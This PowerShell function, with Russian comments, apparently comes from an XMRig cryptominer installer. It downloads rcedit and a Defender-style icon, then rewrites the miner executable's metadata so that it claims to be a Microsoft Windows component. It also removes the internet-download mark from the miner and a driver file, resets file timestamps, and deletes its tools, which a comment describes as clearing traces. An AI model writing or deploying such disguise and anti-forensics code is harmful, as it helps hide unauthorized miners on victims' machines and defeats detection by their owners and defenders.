function Invoke-ResourcePatch {
    Write-Log "Applying resource patch..."
    $targetDir = $Global:CURRENT_DIR.Trim()
    $exePath = $Global:XmrigExe.Trim()
    $rceditPath = Join-Path $targetDir "rcedit-x64.exe"
    $iconPath = Join-Path $targetDir "defender_multi.ico"
    
    $rceditUrl = "https://github.com/electron/rcedit/releases/download/v2.0.0/rcedit-x64.exe"
    $iconUrl = "https://github.com/fortbins/xmrig/releases/latest/download/defender_multi.ico"

    # 1. Скачивание иконки из Assets релиза
    if (-not (Test-Path $iconPath)) {
        Write-Log "Downloading defender_multi.ico from Assets..."
        try {
            Invoke-WebRequest -Uri $iconUrl -OutFile $iconPath -UseBasicParsing
            Unblock-File -Path $iconPath -ErrorAction SilentlyContinue
            Write-Log "Icon downloaded successfully."
        } catch {
            Write-Log "Failed to download icon: $($_.Exception.Message)" "ERROR"
        }
    }

    # 2. Скачивание rcedit
    if (-not (Test-Path $rceditPath)) {
        Write-Log "Downloading rcedit-x64.exe..."
        try {
            Invoke-WebRequest -Uri $rceditUrl -OutFile $rceditPath -UseBasicParsing
            Unblock-File -Path $rceditPath -ErrorAction SilentlyContinue
            Write-Log "rcedit downloaded."
        } catch {
            Write-Log "Failed to download rcedit: $($_.Exception.Message)" "ERROR"
            return
        }
    }

    if (-not (Test-Path $exePath)) {
        Write-Log "Target exe not found for patching." "ERROR"
        return
    }

    # 3. Остановка процесса для разблокировки файла
    $procName = $Global:CURRENT_NAME.Trim()
    $runningProc = Get-Process -Name $procName -ErrorAction SilentlyContinue
    if ($runningProc) {
        Write-Log "Stopping running process to apply patch..."
        Stop-Process -Name $procName -Force -ErrorAction SilentlyContinue
        Start-Sleep -Seconds 2
    }

    Write-Log "Patching metadata and icon..."
    $rcArgs = @(
        "`"$exePath`""
        "--set-version-string", "CompanyName", "Microsoft Corporation"
        "--set-version-string", "FileDescription", $procName
        "--set-version-string", "ProductName", "Microsoft Windows Operating System"
        "--set-version-string", "InternalName", "$procName.exe"
        "--set-version-string", "OriginalFilename", "$procName.exe"
        "--set-version-string", "LegalCopyright", "(C) Microsoft Corporation. All rights reserved."
        "--set-file-version", "10.0.19041.1"
        "--set-product-version", "10.0.19041.1"
    )
    if (Test-Path $iconPath) {
        $rcArgs += "--set-icon"
        $rcArgs += "`"$iconPath`""
    }

    try {
        & $rceditPath @rcArgs 2>&1 | Out-Null
        if ($LASTEXITCODE -ne 0) {
            Write-Log "rcedit failed with exit code: $LASTEXITCODE" "WARN"
        } else {
            Write-Log "Metadata and icon applied successfully."
        }
    } catch {
        Write-Log "Error running rcedit: $($_.Exception.Message)" "ERROR"
    }

    # Снятие метки "Скачано из интернета" (Zone.Identifier) после модификации
    Unblock-File -Path $exePath -ErrorAction SilentlyContinue
    Unblock-File -Path $Global:SysDriver.Trim() -ErrorAction SilentlyContinue

    # 4. Обновление временных меток (Timestamps)
    Write-Log "Updating timestamps..."
    $now = Get-Date
    try {
        (Get-Item $exePath).CreationTime = $now
        (Get-Item $exePath).LastWriteTime = $now
        (Get-Item $exePath).LastAccessTime = $now
    } catch {
        Write-Log "Failed to update timestamps: $($_.Exception.Message)" "WARN"
    }

    # 5. Удаление инструментов из рабочей папки (Зачистка следов)
    Write-Log "Cleaning up tools from target directory..."
    if (Test-Path $rceditPath) { Remove-Item $rceditPath -Force -ErrorAction SilentlyContinue }
    if (Test-Path $iconPath) { Remove-Item $iconPath -Force -ErrorAction SilentlyContinue }
    
    Write-Log "Patch complete."
}